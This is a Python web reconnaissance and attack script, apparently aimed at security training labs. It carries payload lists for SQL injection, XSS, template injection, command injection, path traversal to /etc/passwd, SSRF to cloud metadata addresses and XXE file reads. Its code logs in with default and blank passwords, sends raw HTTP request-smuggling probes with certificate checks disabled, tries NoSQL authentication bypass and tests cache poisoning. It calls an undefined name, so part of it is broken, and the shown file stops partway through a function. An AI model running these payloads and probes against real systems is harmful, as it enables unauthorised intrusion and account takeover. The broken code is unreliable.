#!/usr/bin/env python3
import requests
import re
import sys
import time
import json
import base64
import argparse
import datetime
import socket
import ssl
import urllib.parse
from urllib.parse import urlparse, urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import OrderedDict

BANNER = r"""
╔══════════════════════════════════════════════════════════════╗
║            Web Recon: Initial Enumeration Tool               ║
║  Crawl → Discover → Enumerate → Exploit → Report            ║
╚══════════════════════════════════════════════════════════════╝
"""

DEFAULT_CREDS = "wiener:peter"

def set_default_creds(creds):
    global DEFAULT_CREDS
    DEFAULT_CREDS = creds

# ── CONFIG ─────────────────────────────────────────────────────

DIR_PATHS = [
    "/robots.txt", "/sitemap.xml", "/.well-known/security.txt",
    "/.git/config", "/.git/HEAD", "/backup/", "/cgi-bin/phpinfo.php",
    "/api", "/api/v1", "/api/v2", "/swagger.json", "/swagger-ui/",
    "/openapi.json", "/.env", "/.htaccess", "/.htpasswd",
    "/wp-admin/", "/wp-login.php", "/administrator/", "/admin/",
    "/admin/login", "/console", "/graphql", "/graphiql", "/action/",
    "/debug", "/phpmyadmin/", "/server-status", "/server-info",
    "/.DS_Store", "/web.config", "/crossdomain.xml",
    "/clientaccesspolicy.xml", "/trace.axd", "/elmah.axd",
    "/login", "/logout", "/register", "/signup", "/my-account",
    "/account", "/profile", "/user", "/cart", "/basket", "/checkout",
    "/search", "/filter", "/category", "/post", "/blog", "/product",
    "/products", "/product.json", "/feedback", "/submitFeedback",
    "/contact", "/about", "/health", "/metrics", "/actuator",
    "/actuator/health", "/swagger", "/api-docs", "/v2/api-docs",
    "/v3/api-docs", "/.env.bak", "/.env.prod", "/config.json",
    "/config.php", "/dump", "/phpinfo.php", "/info.php", "/test.php",
    "/oauth/callback", "/oauth/authorize", "/oauth/token",
    "/authenticate", "/api/swagger", "/api/graphql", "/ws",
    "/websocket", "/chat", "/socket", "/live",
]

TECH_INDICATORS = {
    "Server": {
        "Apache": "Apache HTTP Server", "nginx": "Nginx",
        "IIS": "Microsoft IIS", "Express": "Node.js Express",
        "AmazonS3": "AWS S3", "cloudflare": "Cloudflare",
        "openresty": "OpenResty (Nginx+Lua)", "gunicorn": "Gunicorn (Python)",
        "Werkzeug": "Werkzeug (Python Flask)", "Jetty": "Jetty (Java)",
    },
    "X-Powered-By": {
        "PHP": "PHP", "ASP.NET": "ASP.NET",
        "Express": "Express.js", "Next.js": "Next.js",
    },
}

SUSPICIOUS_COOKIES = {
    "JSESSIONID": "Java/Tomcat", "PHPSESSID": "PHP",
    "connect.sid": "Node.js/Express", "session": "Generic Session",
    "csrf": "CSRF Token", "csrfKey": "CSRF Key",
    "XSRF-TOKEN": "CSRF Token", "laravel_session": "Laravel (PHP)",
}

SESSION_COOKIE_NAMES = [
    "session", "sessionid", "JSESSIONID", "PHPSESSID", "connect.sid", "sid",
]

INTERESTING_HEADERS = {
    "X-Cache": "Web Cache Poisoning / Deception",
    "Access-Control-Allow-Origin": "CORS Misconfiguration",
    "Access-Control-Allow-Credentials": "CORS + Credential Theft",
    "Transfer-Encoding": "Potential Smuggling (chunked)",
    "X-Powered-By": "Tech Stack Disclosure",
    "Server": "Server Version Disclosure",
    "X-Forwarded-For": "SSRF / Access Control Bypass",
    "X-Original-URL": "Access Control Bypass",
    "X-Rewrite-URL": "Access Control Bypass",
    "Location": "Open Redirect / SSRF",
    "X-Frame-Options": "Clickjacking Protection",
    "Content-Security-Policy": "CSP Policy",
    "Strict-Transport-Security": "HSTS",
    "Set-Cookie": "Cookie Configuration",
    "WWW-Authenticate": "HTTP Auth",
    "X-Content-Type-Options": "MIME Sniffing Protection",
    "X-XSS-Protection": "XSS Filter",
    "Referrer-Policy": "Referrer Policy",
}



REFLECT_MARKER = "BSCP12345"

SQLI_PAYLOADS = [
    "'", "' AND '1'='1", "' AND '1'='2", "' OR 1=1--",
    "''", "' --", "' #",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=1 onerror=alert(1)>",
    '"onmouseover="alert(1)',
    "'-alert(1)-'",
    "${alert(1)}",
    "{{7*7}}",
]

SSTI_PAYLOADS = [
    "${{<%[%'\"}}%\\", "<%= 7*7 %>", "{{7*7}}",
    "${7*7}", "#{7*7}", "{%7*7%}",
]

COMMAND_INJECTION_PAYLOADS = [
    "|whoami", "`id`", "$(whoami)", "& whoami",
    "|| ping -c 3 127.0.0.1", "; sleep 5",
]

PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%252f..%252f..%252fetc/passwd",
    "/var/www/images/../../../etc/passwd",
    "..%c0%af..%c0%af..%c0%afetc/passwd",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1/admin",
    "http://localhost/admin",
    "http://169.254.169.254/",
    "http://169.254.169.254/latest/meta-data/",
    "http://127.1/%2561dmin",
    "http://0x7f000001/",
    "http://0177.0.0.1/",
]

XXE_PAYLOAD_TEMPLATE = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>"""

NOSQL_PAYLOADS = [
    {"$ne": ""}, {"$gt": ""}, {"$regex": "admin.*"}, {"$where": "1==1"},
]

GRAPHQL_INTROSPECTION = """{"query":"query { __schema { types { name } } }"}"""

CACHE_POISON_HEADERS = [
    "X-Forwarded-Host", "X-Forwarded-Scheme", "X-Host",
    "X-Forwarded-For", "X-Original-URL", "X-Rewrite-URL", "Forwarded",
]

ACCESS_CONTROL_BYPASS_HEADERS = [
    {"X-Original-URL": "/admin"},
    {"X-Rewrite-URL": "/admin"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},
]

SMUGGLE_MARKER = "X-SMUGGLE"

# ── DISPLAY HELPERS ────────────────────────────────────────────

class Color:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RESET = "\033[0m"


def c(color, text):
    return f"{color}{text}{Color.RESET}"


def section(title):
    print(f"\n{c(Color.BOLD, Color.CYAN)}{'='*60}")
    print(f"  {title}")
    print(f"{'='*60}{Color.RESET}")


def finding(severity, msg):
    colors = {
        "CRITICAL": Color.RED, "HIGH": Color.RED,
        "MEDIUM": Color.YELLOW, "LOW": Color.BLUE, "INFO": Color.GREEN,
    }
    col = colors.get(severity, Color.RESET)
    print(f"  [{c(col, severity)}] {msg}")


# ── RECON SESSION ──────────────────────────────────────────────

class ReconSession:
    def __init__(self, target_url):
        self.target = target_url.rstrip("/")
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": "WebRecon/1.0"})
        self.findings = []
        self.tech_stack = {}
        self.endpoints = []
        self.params = set()
        self.forms = []
        self.js_urls = []
        self.cookies = {}
        self.logged_in = False
        self.login_response = None
        self.crawled_urls = set()

    def add_finding(self, severity, category, detail):
        if any(f["severity"] == severity and f["category"] == category and f["detail"] == detail for f in self.findings):
            return
        self.findings.append({
            "severity": severity,
            "category": category,
            "detail": detail,
        })
        finding(severity, f"[{category}] {detail}")

    def get(self, path, **kwargs):
        url = f"{self.target}{path}"
        try:
            return self.session.get(url, timeout=10, allow_redirects=False, **kwargs)
        except requests.exceptions.RequestException:
            return None

    def post(self, path, **kwargs):
        url = f"{self.target}{path}"
        try:
            return self.session.post(url, timeout=10, allow_redirects=False, **kwargs)
        except requests.exceptions.RequestException:
            return None


# ── PHASE 0: CONNECTION & BASELINE ────────────────────────────

def phase0_check_connection(recon):
    section("PHASE 0: Connection & Baseline")
    res = recon.get("")
    if res is None:
        print(c(Color.RED, "  [FATAL] Cannot connect to target"))
        sys.exit(1)
    print(f"  Target: {recon.target}")
    print(f"  Status: {c(Color.GREEN, str(res.status_code))}")
    print(f"  Response Length: {len(res.text)} bytes")
    if res.history:
        print(f"  Redirect Chain: {' → '.join(str(r.status_code) for r in res.history)}")
    if res.cookies:
        print(f"  Cookies ({len(res.cookies)}):")
        for cookie in res.cookies:
            print(f"    {c(Color.YELLOW, cookie.name)} = {cookie.value[:80]}")
            recon.cookies[cookie.name] = cookie.value
            if cookie.name.lower() in [n.lower() for n in SESSION_COOKIE_NAMES]:
                recon.add_finding("INFO", "COOKIE", f"Session cookie '{cookie.name}' set by server")
    recon.add_finding("INFO", "CONNECTIVITY", f"Target reachable — HTTP {res.status_code}")
    return res


# ── CRAWL & LINK EXTRACTION ───────────────────────────────────

def extract_links(recon, html):
    if hasattr(html, 'text'):
        html = html.text
    links = set()
    for match in re.finditer(r'<a[^>]+href=["\']([^"\']+)["\']', html, re.I):
        url = match.group(1)
        if url.startswith("#") or url.startswith("javascript:"):
            continue
        if url.startswith("//"):
            url = f"https:{url}"
        elif url.startswith("/"):
            url = f"{recon.target}{url}"
        elif not url.startswith("http"):
            url = f"{recon.target}/{url}"
        if url.startswith(recon.target) and url not in recon.crawled_urls:
            links.add(url)
    return links


def phase_crawl_discover(recon, baseline_res, depth=1):
    if depth < 1 or baseline_res is None:
        return set()
    to_crawl = extract_links(recon, baseline_res)
    print(f"  Crawled {len(to_crawl)} links from main page")
    for level in range(1, depth):
        if not to_crawl:
            break
        next_level = set()
        for url in to_crawl:
            if url in recon.crawled_urls:
                continue
            recon.crawled_urls.add(url)
            path = url.replace(recon.target, "") or "/"
            res = recon.get(path)
            if res is None:
                continue
            new_links = extract_links(recon, res.text)
            next_level.update(new_links - recon.crawled_urls)
        to_crawl = next_level
        print(f"  Depth {level+1}: {len(to_crawl)} new links")
    return recon.crawled_urls


# ── DIRECTORY & FILE DISCOVERY ─────────────────────────────────

def phaseF1_discover_paths(recon):
    section("Directory & File Discovery")
    print(f"  Probing {len(DIR_PATHS)} common paths...")

    def probe(path):
        return recon.get(path)

    results = []
    with ThreadPoolExecutor(max_workers=10) as pool:
        futures = {pool.submit(probe, p): p for p in DIR_PATHS}
        for f in as_completed(futures):
            results.append(f.result())

    found = []
    for res in sorted([r for r in results if r is not None], key=lambda x: x.request.url):
        path = res.request.url.replace(recon.target, "") or "/"
        status = res.status_code
        length = len(res.text)
        if status in (200, 301, 302, 403, 401, 405, 500):
            marker = ""
            sev = "INFO"
            if status in (403, 401):
                marker = c(Color.YELLOW, " [AUTH REQUIRED]")
                sev = "MEDIUM"
            print(f"  {path:<45} {status} {length:>8}b{marker}")
            check_redirect(recon, res, path)
            if status == 200:
                found.append(path)
                recon.endpoints.append(path)
                if sev != "INFO":
                    recon.add_finding(sev, "EXPOSURE", f"Sensitive path accessible: {path}")
    print(f"\n  Total accessible paths: {c(Color.GREEN, str(len(found)))}")


# ── TECH STACK IDENTIFICATION ──────────────────────────────────

def phase1_2_identify_tech(recon, baseline_res):
    section("STAGE 1: Tech Stack Identification")
    if baseline_res is None:
        return
    headers = baseline_res.headers
    for header_name, indicators in TECH_INDICATORS.items():
        val = headers.get(header_name, "")
        if val:
            for keyword, tech in indicators.items():
                if keyword.lower() in val.lower():
                    print(f"  {header_name}: {val} → {c(Color.YELLOW, tech)}")
                    recon.tech_stack[header_name] = tech
                    recon.add_finding("INFO", "TECH", f"{header_name} reveals: {tech}")
    for cookie_name, tech in SUSPICIOUS_COOKIES.items():
        if cookie_name in baseline_res.cookies:
            val = baseline_res.cookies[cookie_name]
            print(f"  Cookie {cookie_name}={val[:20]}... → {c(Color.YELLOW, tech)}")
            recon.tech_stack["Cookie-" + cookie_name] = tech
            recon.add_finding("INFO", "TECH", f"Cookie {cookie_name} reveals: {tech}")


# ── HEADER ANALYSIS ────────────────────────────────────────────

def phase1_1_analyze_headers(recon, res):
    section("STAGE 1: Response Header Analysis")
    print("  [CORS, Cache Poisoning, Clickjacking, Smuggling indicators]")
    if res is None:
        return
    for name, value in res.headers.items():
        if name in INTERESTING_HEADERS:
            cat = INTERESTING_HEADERS.get(name, name)
            print(f"    {c(Color.YELLOW, name)}: {value[:100]}  [{cat}]")

    if "X-Cache" in res.headers:
        v = res.headers["X-Cache"]
        if "hit" in v.lower():
            recon.add_finding("HIGH", "CACHE", f"X-Cache: {v} — Caching active (cache poisoning/deception)")
    if "Access-Control-Allow-Origin" in res.headers:
        cao = res.headers["Access-Control-Allow-Origin"]
        if cao == "*" or cao == recon.target:
            recon.add_finding("HIGH", "CORS", f"ACAO: {cao} — Potential CORS misconfig")
    if "Access-Control-Allow-Credentials" in res.headers and res.headers["Access-Control-Allow-Credentials"].lower() == "true":
        recon.add_finding("MEDIUM", "CORS", "ACA Credentials: true")
    if "X-Frame-Options" not in res.headers:
        recon.add_finding("MEDIUM", "CLICKJACKING", "X-Frame-Options missing — potential clickjacking")
    if "Content-Security-Policy" in res.headers:
        csp = res.headers["Content-Security-Policy"]
        if "unsafe-inline" in csp or "unsafe-eval" in csp:
            recon.add_finding("MEDIUM", "CSP", "CSP allows unsafe-inline or unsafe-eval")
    if not res.headers.get("X-Content-Type-Options"):
        recon.add_finding("LOW", "HEADERS", "X-Content-Type-Options: nosniff missing")


# ── JS ANALYSIS & DOM XSS ──────────────────────────────────────

def extract_js_urls(recon, res):
    if res is None:
        return
    for match in re.finditer(r'<script[^>]+src=["\']([^"\']+)["\']', res.text, re.I):
        url = match.group(1)
        if url.startswith("//"):
            url = f"https:{url}"
        elif url.startswith("/"):
            url = f"{recon.target}{url}"
        elif not url.startswith("http"):
            url = f"{recon.target}/{url}"
        if url not in recon.js_urls:
            recon.js_urls.append(url)
            print(f"    JS found: {url}")


def check_inline_scripts(recon, res, label=""):
    if res is None or "text/html" not in res.headers.get("Content-Type", ""):
        return
    for match in re.finditer(r'<script[^>]*>(.*?)</script>', res.text, re.I | re.S):
        code = match.group(1).strip()
        if not code or "src=" in match.group(0).lower():
            continue
        for sink, label_text in JS_DANGEROUS_SINKS:
            if sink in code:
                loc = label or res.request.url
                recon.add_finding("MEDIUM", label_text, f"Inline JS at {loc}: {sink}")


def phase1_3_analyze_js(recon, baseline_res=None):
    section("STAGE 1: JavaScript Analysis (DOM XSS)")
    if baseline_res:
        extract_js_urls(recon, baseline_res)
        check_inline_scripts(recon, baseline_res, recon.target)
    for ep in recon.endpoints:
        res = recon.get(ep)
        if res and "text/html" in res.headers.get("Content-Type", ""):
            extract_js_urls(recon, res)
            check_inline_scripts(recon, res, ep)
    if not recon.js_urls:
        print("  No JS files to analyze")
    else:
        print(f"  Analyzing {len(recon.js_urls)} JS files for DOM XSS sinks...")
        for js_url in recon.js_urls:
            try:
                js_res = recon.session.get(js_url, timeout=10)
                for sink, label in JS_DANGEROUS_SINKS:
                    if sink in js_res.text:
                        recon.add_finding("MEDIUM", label, f"JS sink in {js_url}: {sink}")
                api_endpoints = set(re.findall(r'["\'](/(?:api|v1|v2|rest|graphql)[^"\']*)["\']', js_res.text))
                for ep in api_endpoints:
                    if ep not in recon.endpoints:
                        recon.endpoints.append(ep)
                        print(f"    API endpoint from JS: {ep}")
            except requests.exceptions.RequestException:
                pass


# ── REDIRECT CHECK ─────────────────────────────────────────────

def check_redirect(recon, res, label=""):
    if res and res.status_code in (301, 302, 303, 307, 308) and "Location" in res.headers:
        loc = res.headers["Location"]
        loc_host = urlparse(loc).hostname
        target_host = urlparse(recon.target).hostname
        if loc_host and loc_host != target_host:
            msg = f"{label} redirects to {loc_host}" if label else f"Redirect to external host: {loc_host}"
            recon.add_finding("MEDIUM", "REDIRECT", f"{msg} → {loc[:120]}")
            print(f"    {c(Color.RED, '↳ Redirect:')} {loc[:120]}")


# ── DEFAULT LOGIN ──────────────────────────────────────────────

def phase1_4_default_login(recon):
    section("STAGE 1: Default Credential Login (Auth)")
    print(f"  Attempting login with: {c(Color.BOLD, DEFAULT_CREDS)}")
    res = recon.get("/my-account")
    if res is None:
        print("  /my-account not accessible — skipping early login")
        recon.logged_in = False
        return False
    if res.status_code == 200 and "/my-account" in res.url and "login" not in res.url.lower():
        print(f"  {c(Color.GREEN, 'Already logged in (session active)')}")
        recon.logged_in = True
        recon.login_response = res
        return True
    login_url = None
    if res.status_code == 302:
        loc = res.headers.get("Location", "")
        print(f"  /my-account redirects to: {c(Color.YELLOW, loc)}")
        if "/login" in loc:
            print(f"  → Standard login form — trying default creds")
            login_url = loc
        else:
            print(f"  {c(Color.YELLOW, '→ Non-login redirect — unusual auth flow')}")
            recon.add_finding("MEDIUM", "OAUTH", f"/my-account → {loc} — non-standard redirect (OAuth/SSO?)")
            recon.logged_in = False
            return False
    else:
        print(f"  /my-account returned {res.status_code} — trying /login directly")
        login_url = "/login"

    login_res = recon.get(login_url)
    if login_res is None or login_res.status_code != 200:
        print(f"  {login_url} not accessible — skipping login attempt")
        recon.logged_in = False
        return False

    csrf_match = re.search(r'name=["\']csrf["\s]+value=["\']([^"\']+)["\']', login_res.text)
    if not csrf_match:
        csrf_match = re.search(r'value=["\']([^"\']+)["\'][^>]*name=["\']csrf["\']', login_res.text)
    if not csrf_match:
        csrf_match = re.search(r'name=["\']csrfToken["\']\s+value=["\']([^"\']+)["\']', login_res.text)
    if not csrf_match:
        csrf_match = re.search(r'name=["\']_token["\']\s+value=["\']([^"\']+)["\']', login_res.text)
    if not csrf_match:
        csrf_match = re.search(r'name=["\']csrfmiddlewaretoken["\']\s+value=["\']([^"\']+)["\']', login_res.text)
    if not csrf_match:
        csrf_match = re.search(r'name=["\']authenticity_token["\']\s+value=["\']([^"\']+)["\']', login_res.text)
    csrf_token = csrf_match.group(1) if csrf_match else ""

    username, password = DEFAULT_CREDS.split(":")
    data = {"csrf": csrf_token, "username": username, "password": password}
    input_names = set()
    for form in recon.forms:
        for inp in form["inputs"]:
            input_names.add(inp["name"].lower())
    if "email" in input_names and "username" not in input_names:
        data = {"csrf": csrf_token, "email": username, "password": password}
    if "user" in input_names:
        data = {"csrf": csrf_token, "user": username, "password": password}
    if "login" in input_names:
        data = {"csrf": csrf_token, "login": username, "password": password}
    if "log" in input_names:
        data = {"csrf": csrf_token, "log": username, "pwd": password}

    post_res = recon.post(login_url, data=data)
    if post_res and post_res.status_code == 302:
        print(f"  {c(Color.GREEN, 'Default credentials work:')} {DEFAULT_CREDS}")
        recon.add_finding("HIGH", "AUTH", f"Default credentials valid: {DEFAULT_CREDS}")
        recon.logged_in = True
        recon.login_response = post_res
        res_check = recon.get("/my-account")
        if res_check and res_check.status_code == 200 and "login" not in res_check.url.lower():
            print(f"  {c(Color.GREEN, 'Logged in — /my-account accessible')}")
        return True
    blank_pass_data = data.copy()
    blank_pass_data["password"] = ""
    post_blank = recon.post(login_url, data=blank_pass_data)
    if post_blank and post_blank.status_code == 302:
        print(f"  {c(Color.YELLOW, 'Blank password works — auth may be weak')}")
        recon.add_finding("MEDIUM", "AUTH", "Blank password accepted")
        recon.logged_in = True
        recon.login_response = post_blank
        return True
    print(f"  Default credentials ({DEFAULT_CREDS}): Failed")
    recon.logged_in = False
    return False


# ── SESSION & JWT ANALYSIS ─────────────────────────────────────

def phase1_5_analyze_session(recon):
    section("STAGE 1: Session & Cookie Analysis")
    if not recon.logged_in:
        print("  Not logged in — limited cookie analysis")
        res = recon.get("")
        if res and res.cookies:
            for cookie in res.cookies:
                print(f"  {cookie.name}: {cookie.value[:60]}")
                recon.cookies[cookie.name] = cookie.value
        else:
            print("  No cookies set")
        return

    print(f"  {c(Color.GREEN, 'Logged in — session cookies:')}")

    raw_set_cookies = []
    if recon.login_response and "Set-Cookie" in recon.login_response.headers:
        raw = recon.login_response.headers.get("Set-Cookie", "")
        raw_set_cookies = [raw] if raw else []

    for cookie in recon.session.cookies:
        cn = cookie.name if hasattr(cookie, 'name') else str(cookie)
        cv = cookie.value if hasattr(cookie, 'value') else str(cookie)
        print(f"\n    {c(Color.YELLOW, cn)} = {cv[:100]}{'...' if len(cv) > 100 else ''}")
        recon.cookies[cn] = cv

        for raw_sc in raw_set_cookies:
            if cn in raw_sc:
                attrs = []
                for part in raw_sc.split(";"):
                    part = part.strip()
                    if "=" in part and part.split("=")[0].strip().lower() in ("max-age", "domain", "path", "version", "samesite"):
                        k, v = part.split("=", 1)
                        attrs.append(f"{k.strip()}={v.strip()}")
                    elif part.lower() in ("secure", "httponly"):
                        attrs.append(part)
                if attrs:
                    print(f"      Attributes: {', '.join(attrs)}")
                if "Secure" not in raw_sc:
                    recon.add_finding("MEDIUM", "COOKIE", f"Cookie '{cn}' missing Secure flag")
                if "HttpOnly" not in raw_sc:
                    recon.add_finding("MEDIUM", "COOKIE", f"Cookie '{cn}' missing HttpOnly flag")
                if "SameSite=None" in raw_sc:
                    recon.add_finding("MEDIUM", "CSRF", f"Cookie '{cn}' has SameSite=None — CSRF vector")
                break

        parts = cv.split(".")
        if len(parts) == 3 and all(len(p) > 0 for p in parts):
            print(f"    {c(Color.RED, 'JWT DETECTED')}:")
            header = {}
            try:
                header = json.loads(base64.b64decode(parts[0] + "=" * (-len(parts[0]) % 4)))
                print(f"      Header: {c(Color.MAGENTA, json.dumps(header))}")
            except Exception:
                print(f"      Header: {c(Color.RED, '(decode failed)')}")
            try:
                payload = json.loads(base64.b64decode(parts[1] + "=" * (-len(parts[1]) % 4)))
                print(f"      Payload: {c(Color.GREEN, json.dumps(payload))}")
                alg = header.get("alg", "")
                if alg == "none":
                    recon.add_finding("CRITICAL", "JWT", "JWT alg=none")
                if alg in ("HS256", "HS384", "HS512"):
                    print(f"      {c(Color.YELLOW, '→ Symmetric HMAC — try weak key (hashcat -m 16500)')}")
                    recon.add_finding("MEDIUM", "JWT", f"JWT {alg} — test weak key")
                if alg in ("RS256", "RS384", "RS512", "PS256", "ES256"):
                    print(f"      {c(Color.YELLOW, '→ Asymmetric — test algorithm confusion (RS→HS)')}")
                    recon.add_finding("MEDIUM", "JWT", f"JWT {alg} — test alg confusion")
                if "kid" in header:
                    print(f"      {c(Color.YELLOW, '→ kid present — test path traversal')}")
                    recon.add_finding("MEDIUM", "JWT", "JWT has kid field — test kid path traversal")
                if "jwk" in header:
                    print(f"      {c(Color.YELLOW, '→ jwk present — test JWK injection')}")
                    recon.add_finding("MEDIUM", "JWT", "JWT has jwk field — test JWK header injection")
                if "exp" in payload:
                    print(f"      Expires: {datetime.datetime.fromtimestamp(payload['exp'])}")
                if "sub" in payload:
                    print(f"      Subject: {c(Color.CYAN, payload['sub'])}")
            except Exception:
                print(f"      Payload: {c(Color.RED, '(decode failed)')}")
            recon.add_finding("INFO", "JWT", f"JWT token in '{cn}' — alg={header.get('alg', '?')}")
            continue

        if cn in SESSION_COOKIE_NAMES:
            recon.add_finding("INFO", "COOKIE", f"Session cookie '{cn}' detected")
            try:
                d = base64.b64decode(cv.strip() + "=" * (-len(cv.strip()) % 4)).decode("utf-8", errors="replace")
                print(f"      Decoded: {d[:150]}")
                if d.strip().startswith("{") and d.rstrip().endswith("}"):
                    try:
                        sd = json.loads(d)
                        print(f"      {c(Color.GREEN, 'JSON session data')}")
                        for k, v in sd.items():
                            print(f"        {k}: {v}")
                            if k.lower() in ("admin", "isadmin", "role", "privilege"):
                                recon.add_finding("MEDIUM", "SESSION", f"Session '{k}': {v}")
                    except json.JSONDecodeError:
                        pass
                if d.startswith("a:") or d.startswith("O:"):
                    print(f"      {c(Color.RED, 'PHP serialized object!')}")
                    recon.add_finding("HIGH", "DESERIALIZATION", "PHP serialized session")
            except Exception:
                pass

            clean_val = cv.strip()
            if len(clean_val) == 32 and all(ch in "0123456789abcdef" for ch in clean_val):
                print(f"      {c(Color.YELLOW, 'MD5 hash — may be crackable')}")
                recon.add_finding("MEDIUM", "AUTH", f"Cookie '{cn}' is MD5 hash")
            elif len(clean_val) == 64 and all(ch in "0123456789abcdef" for ch in clean_val):
                print(f"      {c(Color.YELLOW, 'SHA-256 hash')}")
                recon.add_finding("MEDIUM", "AUTH", f"Cookie '{cn}' is SHA-256 hash")

        if "stay" in cn.lower() or "remember" in cn.lower():
            try:
                d = base64.b64decode(cv + "=" * (-len(cv) % 4))
                print(f"      Stay-logged-in decoded: {d}")
                recon.add_finding("MEDIUM", "AUTH", f"Stay-logged-in cookie decodable: {d[:100]}")
            except Exception:
                pass

    print(f"\n  Cookie header for replay:")
    ch = "; ".join(f"{c.name}={c.value}" for c in recon.session.cookies if hasattr(c, 'name'))
    print(f"    Cookie: {ch}")


# ── HTTP REQUEST SMUGGLING ────────────────────────────────────

def _smuggle_send_raw(recon, requests_data):
    parsed = urlparse(recon.target)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_ssl = parsed.scheme == "https"
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        if use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.connect((host, port))
        sock.sendall(requests_data)
        resp = b""
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                resp += chunk
            except socket.timeout:
                break
        sock.close()
        return resp
    except Exception:
        return None


def _smuggle_timing(recon, raw_request, timeout=5):
    start = time.time()
    try:
        _smuggle_send_raw(recon, raw_request)
        return time.time() - start
    except Exception:
        return 0


def phase1_6_smuggle_detect(recon):
    section("STAGE 1: HTTP Request Smuggling Detection")
    parsed = urlparse(recon.target)
    host = parsed.hostname
    host_header = parsed.netloc

    bl = _smuggle_timing(recon, f"GET / HTTP/1.1\r\nHost: {host_header}\r\nConnection: keep-alive\r\n\r\n".encode(), 5)
    print(f"  Baseline: {bl:.2f}s")
    threshold = 4.0
    found = False

    print("  [CL.TE] Content-Length front-end → Transfer-Encoding back-end...")
    resp = _smuggle_send_raw(recon, (
        f"POST / HTTP/1.1\r\nHost: {host_header}\r\n"
        f"Content-Length: 16\r\nTransfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n\r\n0\r\n\r\nSMUGGLED\r\n".encode()
    ))
    if resp and b"SMUGGLED" in resp:
        recon.add_finding("HIGH", "SMUGGLING", "CL.TE request smuggling detected (response)")
        found = True
    t = _smuggle_timing(recon, (
        f"POST / HTTP/1.1\r\nHost: {host_header}\r\n"
        f"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n\r\n1\r\nA\r\n0\r\n".encode()
    ), 5)
    if t >= threshold:
        recon.add_finding("HIGH", "SMUGGLING", "CL.TE request smuggling detected (timing)")
        found = True
    print(f"    {'VULNERABLE' if found else 'OK'} (timing: {t:.2f}s)")

    print("  [TE.CL] Transfer-Encoding front-end → Content-Length back-end...")
    t = _smuggle_timing(recon, (
        f"POST / HTTP/1.1\r\nHost: {host_header}\r\n"
        f"Transfer-Encoding: chunked\r\nContent-Length: 6\r\n"
        f"Connection: keep-alive\r\n\r\n0\r\nX\r\n".encode()
    ), 5)
    vuln = t >= threshold
    if vuln:
        recon.add_finding("HIGH", "SMUGGLING", "TE.CL request smuggling detected (timing)")
        found = True
    print(f"    {'VULNERABLE' if vuln else 'OK'} (timing: {t:.2f}s)")

    print("  [TE.TE] Obfuscated Transfer-Encoding...")
    obfs = [
        ("Leading space", f" Transfer-Encoding: chunked"),
        ("Tab before colon", f"Transfer-Encoding\t: chunked"),
        ("Trailing space", f"Transfer-Encoding : chunked"),
        ("Double TE header", f"Transfer-Encoding: xchunked\r\nTransfer-Encoding: chunked"),
    ]
    for name, te_header in obfs:
        raw = (
            f"POST / HTTP/1.1\r\nHost: {host_header}\r\n"
            f"{te_header}\r\nContent-Length: 6\r\n"
            f"Connection: keep-alive\r\n\r\n0\r\nX\r\n"
        )
        t = _smuggle_timing(recon, raw.encode(), 5)
        if t >= threshold:
            recon.add_finding("HIGH", "SMUGGLING", f"TE.TE smuggling via '{name}' (timing)")
            found = True
            print(f"    VULNERABLE via '{name}' ({t:.2f}s)")
        else:
            print(f"    OK via '{name}' ({t:.2f}s)")

    if not found:
        print("  No HTTP request smuggling detected")


# ── CRAWLED URL RECON ─────────────────────────────────────────

def phase_recon_crawled(recon):
    if not recon.crawled_urls:
        return
    section(f"RECON: Crawled URLs ({len(recon.crawled_urls)} total)")
    for url in sorted(recon.crawled_urls):
        path = url.replace(recon.target, "") or "/"
        print(f"\n  [{c(Color.CYAN, url)}]")
        res = recon.get(path)
        if res is None:
            continue
        phase1_1_analyze_headers(recon, res)
        check_redirect(recon, res, url)
        extract_js_urls(recon, res)
        check_inline_scripts(recon, res, url)





# ── STAGE 4: ADVANCED TESTING ──────────────────────────────────

def phase4_advanced(recon):
    section("STAGE 4: Advanced Testing")

    print("  Testing GraphQL introspection...")
    try:
        res = recon.session.post(
            f"{recon.target}/graphql",
            data=GRAPHQL_INTROSPECTION,
            headers={"Content-Type": "application/json"},
            timeout=5,
        )
        if res and res.status_code == 200:
            try:
                data = res.json()
                if "__schema" in str(data):
                    recon.add_finding("HIGH", "GRAPHQL", "Introspection enabled — schema exposed")
                    print("    GraphQL introspection: ENABLED")
            except json.JSONDecodeError:
                pass
    except Exception:
        pass

    print("\n  Testing NoSQL injection...")
    for ep in ["/login", "/api/login", "/api/auth"]:
        for payload_dict in NOSQL_PAYLOADS:
            try:
                res = recon.post(ep, json={"username": "admin", "password": payload_dict})
                if res and res.status_code == 302:
                    recon.add_finding("CRITICAL", "NOSQL", f"NoSQL injection auth bypass at {ep}")
            except Exception:
                pass

    print("\n  Testing cache poisoning headers...")
    for header in CACHE_POISON_HEADERS:
        try:
            res = recon.get("", headers={header: "bscp-test.example.com"})
            if res:
                for check_header in ["X-Cache", "Cache-Control", "Age"]:
                    if check_header in res.headers:
                        print(f"    Cache header when sending {header}: {check_header}: {res.headers[check_header]}")
